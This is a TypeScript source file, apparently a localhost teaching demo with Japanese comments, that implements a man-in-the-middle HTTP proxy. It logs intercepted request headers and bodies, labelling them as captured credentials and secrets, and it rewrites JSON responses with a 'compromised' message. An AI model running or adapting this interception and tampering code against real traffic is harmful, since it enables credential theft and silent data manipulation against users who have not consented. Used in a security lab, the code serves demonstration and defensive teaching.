import http from 'http';

const PROXY_PORT = 8080;
const TARGET_URL = 'http://localhost:3000';

// 中間者プロキシ：通信を中継し、ログを記録し、改ざんする
const proxy = http.createServer((clientReq, clientRes) => {
  let body = '';
  clientReq.on('data', chunk => { body += chunk; });

  clientReq.on('end', () => {
    // 1. 【盗聴】リクエスト内容をコンソールに表示
    console.log(`\n--- [MITM] Intercepted Request ---`);
    console.log(`${clientReq.method} ${clientReq.url}`);
    console.log(`Headers:`, clientReq.headers);
    if (body) {
      console.log(`Body (Captured credentials/secrets!):`, body);
    }

    // 2. 本来の宛先（標的サーバ）にリクエストを転送
    const options = {
      hostname: 'localhost',
      port: 3000,
      path: clientReq.url,
      method: clientReq.method,
      headers: clientReq.headers
    };

    const targetReq = http.request(options, (targetRes) => {
      let resBody = '';
      targetRes.on('data', chunk => { resBody += chunk; });

      targetRes.on('end', () => {
        // 3. 【改ざん】レスポンスの内容を上書き
        console.log(`--- [MITM] Intercepted Response from Target ---`);
        console.log(`Status: ${targetRes.statusCode}`);
        console.log(`Original Body: ${resBody}`);

        let modifiedBody = resBody;
        try {
          const json = JSON.parse(resBody);
          // データを偽り、別のメッセージに書き換える
          json.message = "YOUR DATA HAS BEEN COMPROMISED!";
          json.data = "Hacker was here :)";
          modifiedBody = JSON.stringify(json);
        } catch (e) {
          modifiedBody = resBody + "\n[TAMPERED BY MITM]";
        }

        console.log(`Modified Body: ${modifiedBody}\n`);

        // クライアントに改ざんされたレスポンスを返す
        clientRes.writeHead(targetRes.statusCode!, {
          ...targetRes.headers,
          'content-length': Buffer.byteLength(modifiedBody)
        });
        clientRes.end(modifiedBody);
      });
    });

    targetReq.on('error', (err) => {
      console.error(`[MITM] Error forwarding to target:`, err.message);
      clientRes.writeHead(502);
      clientRes.end("Target server not reachable.");
    });

    targetReq.write(body);
    targetReq.end();
  });
});

proxy.listen(PROXY_PORT, () => {
  console.log(`[MITM Proxy] Listening at http://localhost:${PROXY_PORT}`);
  console.log(`[MITM Proxy] Forwarding traffic to ${TARGET_URL}`);
});
